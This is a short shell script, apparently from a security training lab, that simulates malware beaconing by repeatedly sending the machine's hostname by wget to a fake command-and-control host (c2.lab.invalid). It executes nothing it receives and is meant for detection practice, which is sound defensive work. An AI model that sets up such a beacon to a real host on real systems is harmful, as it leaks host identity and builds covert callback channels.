#!/bin/sh
# Harmless beacon simulation (TI.9): an HTTP GET to the lab's fake C2 every
# BEACON_INTERVAL seconds, like malware checking in. No payload, no commands,
# and the lab network has no route out.
while true; do
  wget -q -O /dev/null "http://c2.lab.invalid/beacon?host=$(hostname)" || true
  sleep "${BEACON_INTERVAL:-15}"
done
